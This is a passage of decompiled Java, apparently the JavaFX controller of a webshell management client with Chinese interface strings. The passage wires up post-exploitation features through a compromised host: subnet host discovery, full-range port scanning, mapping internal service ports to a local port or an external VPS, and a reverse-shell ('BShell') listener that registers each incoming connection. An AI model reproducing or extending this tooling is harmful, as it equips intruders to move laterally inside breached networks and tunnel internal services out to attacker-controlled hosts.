        this.serviceViewRadio.setToggleGroup(group2);
        group2.selectedToggleProperty().addListener((observable2, oldValue, newValue) -> {
            RadioButton radioButton = (RadioButton)newValue;
            if (radioButton.getId().equals("hostViewRadio")) {
                try {
                    this.loadHosts();
                } catch (Exception e) {
                    e.printStackTrace();
                }
                this.switchHostPane("host");
            } else {
                try {
                    this.loadServices();
                } catch (Exception e) {
                    e.printStackTrace();
                }
                this.switchHostPane("service");
            }
        });
        ContextMenu cm = new ContextMenu();
        MenuItem openBtn = new MenuItem("\u8be6\u60c5");
        openBtn.setOnAction(event -> {
            String IPAddress = (String)cm.getUserData();
            try {
                this.expandHost(IPAddress);
                this.switchAssetPane("detail");
            } catch (Exception e) {
                e.printStackTrace();
                this.statusLabel.setText("\u4e3b\u673a\u8be6\u60c5\u521d\u59cb\u5316\u5931\u8d25\u3002");
            }
        });
        MenuItem scanServiceBtn = new MenuItem("\u670d\u52a1\u626b\u63cf");
        scanServiceBtn.setOnAction(event -> {
            String ip = cm.getUserData().toString();
            this.scanService(ip, "1-65535", this.defautThreadSize);
        });
        Menu bShellMenu = new Menu("BShell");
        MenuItem manualAddBtn = new MenuItem("\u624b\u52a8\u6dfb\u52a0...");
        manualAddBtn.setOnAction(event -> {
            String IPAddress = (String)cm.getUserData();
            this.showAddBShellPane(IPAddress);
        });
        Menu getBShellMenu = new Menu("GetShell");
        bShellMenu.getItems().addAll((MenuItem[])new MenuItem[]{manualAddBtn});
        cm.getItems().addAll((MenuItem[])new MenuItem[]{openBtn, scanServiceBtn, bShellMenu});
        Menu pluginMenu = new Menu("\u63d2\u4ef6");
        this.initPluginMenu(pluginMenu);
        cm.getItems().add(pluginMenu);
        MenuItem delBtn = new MenuItem("\u5220\u9664");
        delBtn.setOnAction(event -> {
            String ip = cm.getUserData().toString();
            try {
                this.delHost(ip);
                this.statusLabel.setText(String.format("\u4e3b\u673a%s\u5220\u9664\u6210\u529f\uff1a", ip));
            } catch (Exception exception) {
                this.statusLabel.setText(String.format("\u4e3b\u673a%s\u5220\u9664\u5931\u8d25", ip));
            }
        });
        cm.getItems().add(delBtn);
        MenuItem commentBtn = new MenuItem("\u5907\u6ce8");
        commentBtn.setOnAction(event -> {
            String ip = (String)cm.getUserData();
            Alert alert = Utils.getAlert(Alert.AlertType.INFORMATION);
            alert.setTitle("\u8bf7\u8f93\u5165\u4e3b\u673a\u5907\u6ce8\u4fe1\u606f");
            alert.setHeaderText("\u8bf7\u8f93\u5165\u5907\u6ce8\u4fe1\u606f");
            TextArea commentText = new TextArea();
            GridPane vpsInfoPane = new GridPane();
            vpsInfoPane.setMaxWidth(Double.MAX_VALUE);
            vpsInfoPane.add(commentText, 0, 0);
            alert.getDialogPane().setContent(vpsInfoPane);
            Optional result = alert.showAndWait();
            if (result.isPresent()) {
                String comment = commentText.getText().trim();
                if (result.get() == ButtonType.OK) {
                    try {
                        this.hostDao.updateComment(ip, comment);
                        this.statusLabel.setText(String.format("\u4e3b\u673a%s\u5907\u6ce8\u5df2\u66f4\u65b0\u3002", ip));
                    } catch (Exception e) {
                        this.statusLabel.setText(String.format("\u4e3b\u673a\u5907\u6ce8\u66f4\u65b0\u5931\u8d25\uff1a%s", e.getMessage()));
                        e.printStackTrace();
                    }
                }
            }
        });
        cm.getItems().add(commentBtn);
        this.hostContextMenu = cm;
        this.addHostBtn.setOnAction(event -> {
            String IPAddress = Utils.showInputBox("\u8f93\u5165", "\u8bf7\u8f93\u5165\u4e3b\u673a\u4fe1\u606f", "IP\u5730\u5740\uff1a", "");
            if (IPAddress == null) {
                return;
            }
            if (Utils.checkIP(IPAddress)) {
                try {
                    this.addHost(IPAddress);
                } catch (Exception e) {
                    Utils.showErrorMessage("\u63d0\u793a", "\u6dfb\u52a0\u5931\u8d25" + e.getMessage());
                    e.printStackTrace();
                }
            } else {
                Utils.showErrorMessage("\u63d0\u793a", "IP\u683c\u5f0f\u9519\u8bef\u3002");
            }
        });
        this.doScanBtn.setOnAction(event -> {
            Alert alert = new Alert(Alert.AlertType.INFORMATION);
            alert.setTitle("\u4e3b\u52a8\u626b\u63cf");
            alert.setHeaderText("\u8bf7\u8f93\u5165\u626b\u63cfIP\u8303\u56f4\uff1a");
            Label label = new Label("IP\u5730\u5740\uff1a");
            TextArea ipaddrText = new TextArea();
            String range = "";
            for (String ip : this.getLocalIpArr()) {
                String start = ip.substring(0, ip.lastIndexOf(".")) + ".1";
                String stop = ip.substring(0, ip.lastIndexOf(".")) + ".254";
                range = range + start + "-" + stop + ",\n";
            }
            range = range.endsWith(",") ? range.substring(0, range.length() - 1) : range;
            ipaddrText.setText(range);
            GridPane hostInfoPane = new GridPane();
            hostInfoPane.setMaxWidth(Double.MAX_VALUE);
            hostInfoPane.add(label, 0, 0);
            hostInfoPane.add(ipaddrText, 1, 0);
            alert.getDialogPane().setContent(hostInfoPane);
            Optional result = alert.showAndWait();
            if (!result.isPresent()) {
                return;
            }
            if (result.get() == ButtonType.OK) {
                try {
                    String ips = ipaddrText.getText();
                    ips = ips.replace("\n", ",").replace(",,", ",");
                    this.scanAliveHosts(ips, false);
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        });
        this.returnListBtn.setOnAction(event -> this.switchAssetPane("list"));
        this.fastServiceScanBtn.setOnAction(event -> {
            String ipRange = this.getLocalIpRange(false);
            Optional<ButtonType> result = Utils.showConfirmMessage("\u63d0\u793a", "\u5373\u5c06\u5bf9\u4e0b\u5217IP\u5217\u8868\u8fdb\u884c\u5168\u7aef\u53e3\u626b\u63cf\uff1a\n" + this.getLocalIpRange(true));
            if (result.isPresent() && result.get() == ButtonType.OK) {
                this.scanService(ipRange, "1-65535", this.defautThreadSize);
            }
        });
        this.custServiceScanBtn.setOnAction(event -> this.showCustomServiceScan());
        this.filterTxt.setOnKeyPressed(keyEvent -> {
            if (keyEvent.getCode() == KeyCode.ENTER) {
                String keyword = this.filterTxt.getText();
                String type = "service";
                if (this.hostViewRadio.isSelected()) {
                    type = "host";
                }
                try {
                    this.filter(type, keyword);
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        });
    }

    private void initServiceDetailContextMenu() {
        ContextMenu cm = new ContextMenu();
        MenuItem reScanBtn = new MenuItem("\u91cd\u626b\u8be5\u7aef\u53e3");
        reScanBtn.setOnAction(event -> {
            System.out.println(event.getSource());
            System.out.println(event.getTarget());
            Service service = (Service)cm.getUserData();
            Host host = null;
            try {
                host = this.hostDao.findHostById(service.getHostId());
            } catch (Exception e) {
                e.printStackTrace();
            }
            String ip = host.getIp();
            this.scanService(ip, service.getPort() + "", "1");
        });
        cm.getItems().add(reScanBtn);
        MenuItem localPortMapBtn = new MenuItem("\u672c\u5730");
        MenuItem remoteortMapBtn = new MenuItem("VPS...");
        localPortMapBtn.setOnAction(event -> {
            String ip;
            Service service = (Service)cm.getUserData();
            Host host = null;
            try {
                host = this.hostDao.findHostById(service.getHostId());
            } catch (Exception e) {
                e.printStackTrace();
            }
            String targetIp = ip = host.getIp();
            String targetProt = service.getPort() + "";
            String remoteIp = "0.0.0.0";
            String remotePort = Utils.showInputBox("\u8f93\u5165", "\u8bf7\u6307\u5b9a\u9700\u8981\u6620\u5c04\u5230\u672c\u5730\u7684\u7aef\u53e3\u53f7", "\u7aef\u53e3\uff1a", targetProt);
            if (remotePort == null) {
                return;
            }
            this.tunnelService.createLocalPortMap(remoteIp, remotePort, targetIp, targetProt);
            Tunnel tunnel = new Tunnel();
            tunnel.setTargetIp(targetIp);
            tunnel.setTargetPort(targetProt);
            tunnel.setRemoteIp(remoteIp);
            tunnel.setRemotePort(targetProt);
            tunnel.setShellId(this.shellID);
            tunnel.setStatus(Constants.TUNNEL_STATUS_ALIVE);
            try {
                this.addTunnel(tunnel);
            } catch (Exception exception) {
                this.statusLabel.setText("\u96a7\u9053\u5efa\u7acb\u6210\u529f\uff0c\u5165\u5e93\u5931\u8d25\u3002");
            }
        });
        Menu portMapMenu = new Menu("\u6620\u5c04\u81f3");
        portMapMenu.getItems().addAll((MenuItem[])new MenuItem[]{localPortMapBtn, remoteortMapBtn});
        cm.getItems().add(portMapMenu);
        remoteortMapBtn.setOnAction(event -> {
            Alert alert = new Alert(Alert.AlertType.INFORMATION);
            alert.setTitle("\u8bf7\u8f93\u5165VPS\u4fe1\u606f");
            alert.setHeaderText("\u8bf7\u8f93\u5165\u4e3b\u673a\u4fe1\u606f");
            TextField vpsIPText = new TextField();
            TextField vpsPortText = new TextField();
            GridPane vpsInfoPane = new GridPane();
            vpsInfoPane.setMaxWidth(Double.MAX_VALUE);
            vpsInfoPane.add(new Label("IP\u5730\u5740\uff1a"), 0, 0);
            vpsInfoPane.add(vpsIPText, 1, 0);
            vpsInfoPane.add(new Label("\u7aef\u53e3\uff1a"), 0, 1);
            vpsInfoPane.add(vpsPortText, 1, 1);
            alert.getDialogPane().setContent(vpsInfoPane);
            Optional result = alert.showAndWait();
            if (result.isPresent()) {
                String vpsIp = vpsIPText.getText().trim();
                String vpsPort = vpsPortText.getText().trim();
                if (!Utils.checkIP(vpsIp) || !Utils.checkPort(vpsPort)) {
                    return;
                }
                Service service = (Service)cm.getUserData();
                Host host = null;
                try {
                    host = this.hostDao.findHostById(service.getHostId());
                } catch (Exception e) {
                    e.printStackTrace();
                }
                String ip = host.getIp();
                if (result.get() == ButtonType.OK) {
                    try {
                        JSONObject resultObj = this.currentShellService.createRemotePortMap(ip, service.getPort() + "", vpsIp, vpsPort);
                        String status = resultObj.getString("status");
                        if (status.equals("success")) {
                            this.statusLabel.setText("\u670d\u52a1\u7aef\u53e3:" + service.getPort() + "\u6620\u5c04\u6210\u529f\uff0c\u8bf7\u8fde\u63a5VPS:" + vpsIp + ":" + vpsPort);
                        } else {
                            this.statusLabel.setText("\u670d\u52a1\u7aef\u53e3:" + service.getPort() + "\u6620\u5c04\u5931\u8d25\u3002");
                        }
                    } catch (Exception e) {
                        this.statusLabel.setText("\u670d\u52a1\u7aef\u53e3:" + service.getPort() + "\u6620\u5c04\u5931\u8d25\uff1a" + e.getMessage());
                        e.printStackTrace();
                    }
                }
            }
        });
        MenuItem connectBtn = new MenuItem("\u8fdc\u7a0b\u684c\u9762");
        MenuItem delBtn = new MenuItem("\u5220\u9664");
        delBtn.setOnAction(event -> {});
        cm.getItems().add(delBtn);
        this.serviceContextMenu = cm;
    }

    private void initMainContextMenu() {
        ContextMenu cm = new ContextMenu();
        MenuItem scanHostBtn = new MenuItem("\u4e3b\u673a\u53d1\u73b0\uff08C\u6bb5\uff09");
        scanHostBtn.setOnAction(event -> {
            if (this.hostFlowPane.getChildren().size() > 1) {
                Optional<ButtonType> result = Utils.showConfirmMessage("\u786e\u8ba4", "\u8be5\u64cd\u4f5c\u4f1a\u6e05\u7a7a\u73b0\u6709\u4e3b\u673a\u5217\u8868\u5e76\u91cd\u65b0\u626b\u63cf\uff0c\u662f\u5426\u7ee7\u7eed\uff1f");
                if (!result.isPresent()) {
                    return;
                }
                if (result.get() == ButtonType.CANCEL) {
                    return;
                }
            }
            String range = "";
            for (String ip : this.getLocalIpArr()) {
                String start = ip.substring(0, ip.lastIndexOf(".")) + ".1";
                String stop = ip.substring(0, ip.lastIndexOf(".")) + ".254";
                range = range + start + "-" + stop + ",";
            }
            range = range.endsWith(",") ? range.substring(0, range.length() - 1) : range;
            this.scanAliveHosts(range, true);
        });
        MenuItem scanServiceBtn = new MenuItem("\u670d\u52a1\u8bc6\u522b");
        scanServiceBtn.setOnAction(event -> {
            StringBuilder sb = new StringBuilder();
            try {
                List<Host> hostList = this.hostDao.findHostByShellId(this.shellID);
                for (Host host : hostList) {
                    sb.append(host.getIp() + ",");
                }
            } catch (Exception exception) {
                exception.printStackTrace();
            }
            String ipList = sb.toString();
            String portList = "1-65535";
            this.scanService(ipList, portList, this.defautThreadSize);
        });
        MenuItem refreshBtn = new MenuItem("\u5237\u65b0");
        refreshBtn.setOnAction(event -> {
            try {
                this.loadHosts();
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        cm.getItems().addAll((MenuItem[])new MenuItem[]{scanHostBtn, scanServiceBtn, refreshBtn});
        this.mainContextMenu = cm;
        this.hostFlowPane.setOnContextMenuRequested(event -> this.mainContextMenu.show(this.hostFlowPane.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0));
    }

    private void initBShellBoxContextMenu() {
        ContextMenu cm = new ContextMenu();
        MenuItem openConsoleBtn = new MenuItem("\u6253\u5f00BShell\uff08\u547d\u4ee4\u884c\uff09");
        openConsoleBtn.setStyle("-fx-font-weight:bold");
        openConsoleBtn.setOnAction(event -> {
            try {
                BShell bShell = (BShell)this.bShellContextMenu.getUserData();
                if (bShell == null) {
                    return;
                }
                this.switchBShellPane("console");
                this.openBShellConsole(bShell);
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        MenuItem openGUIBtn = new MenuItem("\u6253\u5f00BShell\uff08GUI\uff09");
        openGUIBtn.setOnAction(event -> {
            try {
                BShell bShell = (BShell)this.bShellContextMenu.getUserData();
                if (bShell == null) {
                    return;
                }
                this.switchBShellPane("gui");
                this.openBShellGui(bShell);
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        MenuItem delBShellBtn = new MenuItem("\u5220\u9664BShell");
        delBShellBtn.setOnAction(event -> {
            BShell bShell = (BShell)this.bShellContextMenu.getUserData();
            if (bShell == null) {
                return;
            }
            try {
                this.bShellDao.deleteById(bShell.getId());
                this.loadBShellList();
                this.statusLabel.setText("BShell\u5220\u9664\u6210\u529f\u3002");
                Runnable runner = () -> {
                    String target = new JSONObject(bShell.getBody()).getString("target");
                    try {
                        this.currentShellService.closeBShell(target, bShell.getType() + "");
                    } catch (Exception exception) {
                        exception.printStackTrace();
                    }
                };
                Thread worker = new Thread(runner);
                worker.start();
                this.workList.add(worker);
            } catch (Exception exception) {
                this.statusLabel.setText("BShell\u5220\u9664\u5931\u8d25\u3002");
                exception.printStackTrace();
            }
        });
        cm.getItems().addAll((MenuItem[])new MenuItem[]{openConsoleBtn, openGUIBtn, delBShellBtn});
        cm.getItems().add(new SeparatorMenuItem());
        MenuItem addBtn = new MenuItem("\u65b0\u589eBShell...");
        addBtn.setOnAction(event -> this.showAddBShellPane(""));
        MenuItem startReverseBtn = new MenuItem("\u5f00\u542f\u53cd\u5411\u76d1\u542c");
        startReverseBtn.setOnAction(event -> {
            if (this.waitReverse) {
                Utils.showInfoMessage("\u63d0\u793a", "\u5f53\u524d\u5df2\u7ecf\u5f00\u542f\u53cd\u5411\u76d1\u542c\uff0c\u65e0\u9700\u91cd\u590d\u5f00\u542f\u3002");
                return;
            }
            Runnable runner = () -> {
                try {
                    JSONObject responseObj = this.currentShellService.listenBShell("");
                    String status = responseObj.getString("status");
                    String msg = responseObj.getString("msg");
                    if (status.equals("success")) {
                        this.listenPort = msg;
                        Platform.runLater(() -> this.addBShellReverseTemplate(this.listenPort));
                        System.out.println(responseObj);
                        this.waitReverse = true;
                        while (this.waitReverse) {
                            responseObj = this.currentShellService.listReverseBShell();
                            System.out.println(responseObj);
                            status = responseObj.getString("status");
                            msg = responseObj.getString("msg");
                            if (status.equals("success")) {
                                JSONArray reversBShellArr = new JSONArray(msg);
                                for (int i = 0; i < reversBShellArr.length(); ++i) {
                                    Platform.runLater(() -> this.clearReverseBShellBox());
                                    JSONObject bShellObj = reversBShellArr.getJSONObject(i);
                                    bShellObj = Utils.DecodeJsonObj(bShellObj);
                                    String target = bShellObj.getString("target");
                                    String ip = target.split(":")[0];
                                    Host host = this.hostDao.findHostByShellIdAndIp(this.shellID, ip);
                                    if (host == null) {
                                        host = new Host();
                                        host.setShellId(this.shellID);
                                        host.setIp(ip);
                                        host.setAddTime(Utils.getCurrentDate());
                                        this.hostDao.addEntity(host);
                                        host = this.hostDao.findHostByShellIdAndIp(this.shellID, ip);
                                    }
                                    System.out.println(bShellObj);
                                    BShell bShell = new BShell();
                                    bShellObj.put("type", "native");
                                    bShellObj.put("listenPort", this.listenPort);
                                    bShell.setName(target);
                                    bShell.setBody(bShellObj.toString());
                                    bShell.setType(Constants.BSHELL_TYPE_TCP_REVERSE);
                                    bShell.setHostId(host.getId());
                                    Platform.runLater(() -> {
                                        try {
                                            this.addBShellBox(bShell);
                                        } catch (Exception exception) {
                                            exception.printStackTrace();
                                        }
                                    });
                                    try {
                                        this.bShellDao.addEntity(bShell);
                                        continue;
                                    } catch (AlreadyExistException alreadyExistException) {
                                        // empty catch block
                                    }
                                }
                            }
                            Thread.sleep(10000L);
                        }
                    } else {
                        String finalMsg = msg;
                        Platform.runLater(() -> this.statusLabel.setText("\u53cd\u5411\u76d1\u542c\u5f00\u542f\u5931\u8d25\uff1a" + finalMsg));
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
            };
            Thread worker = new Thread(runner);
            worker.start();
            this.workList.add(worker);
        });
        MenuItem refreshBtn = new MenuItem("\u5237\u65b0\u5217\u8868");
        refreshBtn.setOnAction(event -> {
            this.loadBShellList();
            try {
                JSONObject responseObj = this.currentShellService.listBShell();
                System.out.println(responseObj.get("msg"));
                JSONArray bShellArr = new JSONArray(responseObj.getString("msg"));
                for (int i = 0; i < bShellArr.length(); ++i) {
                    JSONObject bShellObj = bShellArr.getJSONObject(i);
                    bShellObj = Utils.DecodeJsonObj(bShellObj);
                    BShell bShell = new BShell();
                    bShell.setType(Constants.BSHELL_TYPE_TCP_REVERSE);
                    bShell.setStatus(Constants.SHELL_STATUS_ALIVE);
                    JSONObject bodyObj = new JSONObject();
                    String target = bShellObj.getString("target");
                    String targetIp = target.split(":")[0];
                    bodyObj.put("type", "native");
                    bodyObj.put("target", target);
                    bShell.setBody(bodyObj.toString());
                    try {
                        Host childHost = this.hostDao.findHostByShellIdAndIp(this.shellID, targetIp);
                        if (childHost == null) {
                            childHost = new Host();
                            childHost.setIp(targetIp);
                            childHost.setShellId(this.shellID);
                            childHost.setAddTime(Utils.getCurrentDate());
                            childHost.setComment("\u6765\u6e90\uff1a\u53cd\u5f39BShell");
                            this.hostDao.addEntity(childHost);
                            this.addHostBox(targetIp);
                            childHost = this.hostDao.findHostByShellIdAndIp(this.shellID, targetIp);
                        }
                        bShell.setHostId(childHost.getId());
                    } catch (Exception exception) {
                        // empty catch block
                    }
                    this.addBShellBox(bShell);
                }
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        MenuItem checkAliveBtn = new MenuItem("\u76d1\u6d4b\u5b58\u6d3b\u72b6\u6001");
        checkAliveBtn.setOnAction(event -> {
            this.loadBShellList();
            try {
                JSONObject responseObj = this.currentShellService.listBShell();
                JSONArray bShellArr = new JSONArray(responseObj.getString("msg"));
                for (int i = 0; i < bShellArr.length(); ++i) {
                    JSONObject bShellObj = bShellArr.getJSONObject(i);
                    bShellObj = Utils.DecodeJsonObj(bShellObj);
                }
            } catch (Exception exception) {
                exception.printStackTrace();
            }
        });
        MenuItem cleanBShellBtn = new MenuItem("\u6e05\u7406\u5931\u6548BShell");
        cm.getItems().addAll((MenuItem[])new MenuItem[]{addBtn, startReverseBtn, refreshBtn});
        this.bShellContextMenu = cm;
        this.bShellFlowPane.setOnContextMenuRequested(event -> {
            this.bShellContextMenu.show(this.bShellFlowPane.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
            event.consume();
        });
        ContextMenu shellAllBoxContextMenu = new ContextMenu();
        this.bShellScrollPane.setOnContextMenuRequested(event -> {
            this.bShellContextMenu.show(this.bShellFlowPane.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
            event.consume();
        });
    }

    private void clearReverseBShellBox() {
        HashSet<Node> nodeSet = new HashSet<Node>();
        for (Node box : this.bShellFlowPane.getChildren()) {
            BShell bShell = (BShell)box.getUserData();
            if (bShell == null || bShell.getType() != Constants.BSHELL_TYPE_TCP_REVERSE && bShell.getType() != Constants.BSHELL_TYPE_HTTP_REVERSE) continue;
            nodeSet.add(box);
        }
        this.bShellFlowPane.getChildren().removeAll((Collection<?>)nodeSet);
    }

    private void addTunnel(Tunnel tunnel) throws Exception {
        try {
            this.tunnelDao.addEntity(tunnel);
        } catch (AlreadyExistException alreadyExistException) {
            // empty catch block
        }
        this.addTunnelBox(tunnel);
    }

    private void addTunnelBox(Tunnel tunnel) throws Exception {
        String type = "";
        switch (tunnel.getType()) {
            case 0: {
                type = "\u6b63\u5411\uff08TCP\uff09";
                break;
            }
            case 1: {
                type = "\u6b63\u5411\uff08HTTP\uff09";
                break;
            }
            case 2: {
                type = "\u53cd\u5411\uff08TCP\uff09";
                break;
            }
            case 3: {
                type = "\u53cd\u5411\uff08HTTP\uff09";
            }
        }
        String targetIp = tunnel.getTargetIp();
        String targetPort = tunnel.getTargetPort();
        String remoteIp = tunnel.getRemoteIp();
        String remotePort = tunnel.getRemotePort();
        VBox box = new VBox();
        Label targetIpLabel = new Label("\u3010\u76ee\u6807IP\u3011\uff1a" + targetIp);
        targetIpLabel.setStyle("-fx-text-fill:#00ff00");
        Label targetPortLabel = new Label("\u3010\u76ee\u6807\u7aef\u53e3\u3011\uff1a" + targetPort);
        targetPortLabel.setStyle("-fx-text-fill:#00ff00");
        Label remoteIpLabel = new Label("\u3010\u672c\u5730IP\u3011\uff1a" + remoteIp);
        remoteIpLabel.setStyle("-fx-text-fill:#00ff00");
        Label remotePortLabel = new Label("\u3010\u672c\u5730\u7aef\u53e3\u3011\uff1a" + remotePort);
        remotePortLabel.setStyle("-fx-text-fill:#00ff00");
        Label statusLabel = new Label("\u3010\u72b6\u6001\u3011\uff1a" + (tunnel.getStatus() == Constants.TUNNEL_STATUS_ALIVE ? "\u5df2\u6253\u5f00" : "\u5df2\u5173\u95ed"));
        statusLabel.setStyle("-fx-text-fill:#00ff00");
        box.getChildren().addAll((Node[])new Node[]{targetIpLabel, targetPortLabel, remoteIpLabel, remotePortLabel, statusLabel});
        box.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
        box.setPadding(new Insets(5.0));
        box.setPrefWidth(300.0);
        box.setUserData(tunnel);
        box.setSpacing(10.0);
        VBox.setMargin(box, new Insets(10.0, 0.0, 0.0, 0.0));
        box.hoverProperty().addListener((observable2, oldValue, newValue) -> {
            if (newValue.booleanValue()) {
                this.setBoxBackground(box);
            } else {
                this.removeBoxBackground(box);
            }
        });
        box.setOnContextMenuRequested(event -> {
            this.tunnelItemContextMenu.setUserData(tunnel);
            MenuItem toggleItem = (MenuItem)this.tunnelItemContextMenu.getItems().get(0);
            if (tunnel.getStatus() == Constants.TUNNEL_STATUS_ALIVE) {
                toggleItem.setText("\u5173\u95ed\u96a7\u9053");
                toggleItem.setUserData("close");
            } else {
                toggleItem.setText("\u6253\u5f00\u96a7\u9053");
                toggleItem.setUserData("open");
            }
            this.tunnelItemContextMenu.show(this.tunnelFlowPane.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
            event.consume();
        });
        this.tunnelFlowPane.getChildren().add(box);
    }

    private void updateTunnelBox(Tunnel tunnel) {
        for (Node box : this.tunnelFlowPane.getChildren()) {
            if (box.getUserData() != tunnel) continue;
            Label targetIpLabel = (Label)((VBox)box).getChildren().get(0);
            targetIpLabel.setText("\u3010\u76ee\u6807IP\u3011\uff1a" + tunnel.getTargetIp());
            Label targetPortLabel = (Label)((VBox)box).getChildren().get(1);
            targetPortLabel.setText("\u3010\u76ee\u6807\u7aef\u53e3\u3011\uff1a" + tunnel.getTargetPort());
            Label remoteIpLabel = (Label)((VBox)box).getChildren().get(2);
            remoteIpLabel.setText("\u3010\u672c\u5730IP\u3011\uff1a" + tunnel.getRemoteIp());
            Label remotePortLabel = (Label)((VBox)box).getChildren().get(3);
            remotePortLabel.setText("\u3010\u672c\u5730\u7aef\u53e3\u3011\uff1a" + tunnel.getRemotePort());
            remotePortLabel.setStyle("-fx-text-fill:#00ff00");
            Label statusLabel = (Label)((VBox)box).getChildren().get(4);
            statusLabel.setText("\u3010\u72b6\u6001\u3011\uff1a" + (tunnel.getStatus() == Constants.BSHELL_STATUS_ALIVE ? "\u5df2\u6253\u5f00" : "\u5df2\u5173\u95ed"));
            return;
        }
    }

    private void addBShellBox(BShell bShell) throws Exception {
        Host host = this.hostDao.findHostById(bShell.getHostId());
        String type = "";
        switch (bShell.getType()) {
            case 0: {
                type = "\u6b63\u5411\uff08TCP\uff09";
                break;
            }
            case 1: {
                type = "\u6b63\u5411\uff08HTTP\uff09";
                break;
            }
            case 2: {
                type = "\u53cd\u5411\uff08TCP\uff09";
                break;
            }
            case 3: {
                type = "\u53cd\u5411\uff08HTTP\uff09";
            }
        }
        VBox box = new VBox();
        Label portLabel = new Label("\u3010\u7c7b\u578b\u3011\uff1a" + type);
        portLabel.setStyle("-fx-text-fill:#00ff00");
        Label serviceLabel = new Label("\u3010\u4e3b\u673a\u3011\uff1a" + host.getIp());
        serviceLabel.setStyle("-fx-text-fill:#00ff00");
        Label versionLabel = new Label("\u3010\u8be6\u60c5\u3011\uff1a" + bShell.getBody());
        versionLabel.setStyle("-fx-text-fill:#00ff00");
        versionLabel.setWrapText(true);
        Label bannerLabel = new Label("\u3010\u72b6\u6001\u3011\uff1a" + (bShell.getStatus() == Constants.BSHELL_STATUS_ALIVE ? "\u53ef\u7528" : "\u5931\u6548"));
        bannerLabel.setStyle("-fx-text-fill:#00ff00");
        box.getChildren().addAll((Node[])new Node[]{portLabel, serviceLabel, versionLabel});
        box.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
        box.setPadding(new Insets(5.0));
        box.setPrefWidth(300.0);
        box.setUserData(bShell);
        box.setSpacing(10.0);
        VBox.setMargin(box, new Insets(10.0, 0.0, 0.0, 0.0));
        box.hoverProperty().addListener((observable2, oldValue, newValue) -> {
            if (newValue.booleanValue()) {
                this.setBoxBackground(box);
            } else {
                this.removeBoxBackground(box);
            }
        });
        box.setOnContextMenuRequested(event -> {
            this.bShellContextMenu.setUserData(bShell);
            this.bShellContextMenu.show(this.bShellFlowPane.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
        });
        this.bShellFlowPane.getChildren().add(box);
    }

    private void delBShellReverseTemplate() {
        for (Node box : this.bShellFlowPane.getChildren()) {
            if (box.getUserData() != null) continue;
            this.bShellFlowPane.getChildren().remove(box);
            break;
        }
    }

    private void addBShellReverseTemplate(String listenPort) {
        this.delBShellReverseTemplate();
        VBox box = new VBox();
        Label portLabel = new Label("\u3010\u7c7b\u578b\u3011\uff1a\u53cd\u5411");
        portLabel.setStyle("-fx-text-fill:#00ff00");
        Label serviceLabel = new Label("\u3010\u4e3b\u673a\u3011\uff1a\u7b49\u5f85\u8fde\u63a5\u2026\u2026");
        serviceLabel.setStyle("-fx-text-fill:#00ff00");
        Label versionLabel = new Label("\u3010\u8be6\u60c5\u3011\uff1a\u6b63\u5728\u76d1\u542c\u670d\u52a1\u5668\u7aef\u53e3\uff1a" + listenPort + "\u2026\u2026");
        versionLabel.setStyle("-fx-text-fill:#00ff00");
        versionLabel.setWrapText(true);
        Label bannerLabel = new Label("\u3010\u72b6\u6001\u3011\uff1a\u7b49\u5f85\u8fde\u63a5\u2026\u2026");
        bannerLabel.setStyle("-fx-text-fill:#00ff00");
        box.getChildren().addAll((Node[])new Node[]{portLabel, serviceLabel, versionLabel, bannerLabel});
        box.setStyle("-fx-border-width: 1; -fx-border-insets: 5; -fx-border-style: dashed; -fx-border-color: green;");
        box.setPadding(new Insets(5.0));
        box.setPrefWidth(300.0);
        box.setSpacing(10.0);
        VBox.setMargin(box, new Insets(10.0, 0.0, 0.0, 0.0));
        box.hoverProperty().addListener((observable2, oldValue, newValue) -> {
            if (newValue.booleanValue()) {
                this.setBoxBackground(box);
            } else {
                this.removeBoxBackground(box);
            }
        });
        ContextMenu contextMenu = new ContextMenu();
        MenuItem stopListen = new MenuItem("\u505c\u6b62\u53cd\u5411\u76d1\u542c");
        stopListen.setOnAction(event -> {
            this.waitReverse = false;
            Runnable runner = () -> {
                try {
                    this.currentShellService.stopReverseBShell();
                    Platform.runLater(() -> {
                        this.delBShellReverseTemplate();
                        this.statusLabel.setText("\u670d\u52a1\u4fa7\u53cd\u5411BShell\u76d1\u542c\u7aef\u53e3\u5df2\u5173\u95ed\u3002");
                    });
                } catch (Exception e) {
                    Platform.runLater(() -> this.statusLabel.setText("\u8bf7\u6c42\u5931\u8d25\uff1a" + e.getMessage()));
                }
            };
            Thread worker = new Thread(runner);
            worker.start();
            this.workList.add(worker);
        });
        MenuItem reListen = new MenuItem("\u6362\u7aef\u53e3\u76d1\u542c");
        reListen.setOnAction(event -> {
            String newlistenPort = Utils.showInputBox("\u8bf7\u8f93\u5165", "\u8f93\u5165\u9700\u8981\u91cd\u65b0\u76d1\u542c\u7684\u7aef\u53e3\u53f7", "\u7aef\u53e3\uff1a", "");
            if (newlistenPort != null) {
                try {
                    this.currentShellService.stopReverseBShell();
                    JSONObject responseObj = this.currentShellService.listenBShell(newlistenPort);
                    String status = responseObj.getString("status");
                    if (status.equals("success")) {
                        this.addBShellReverseTemplate(newlistenPort);
                    } else {
                        this.statusLabel.setText("\u6362\u7aef\u53e3\u76d1\u542c\u5931\u8d25");
                    }
                } catch (Exception exception) {
                    exception.printStackTrace();
                    this.statusLabel.setText("\u6362\u7aef\u53e3\u76d1\u542c\u5931\u8d25:" + exception.getMessage());
                }
            }
        });
        contextMenu.getItems().addAll((MenuItem[])new MenuItem[]{stopListen, reListen});
        box.setOnContextMenuRequested(event -> {
            contextMenu.show(this.bShellFlowPane.getScene().getWindow(), event.getScreenX() + 5.0, event.getScreenY() + 5.0);
            event.consume();
        });
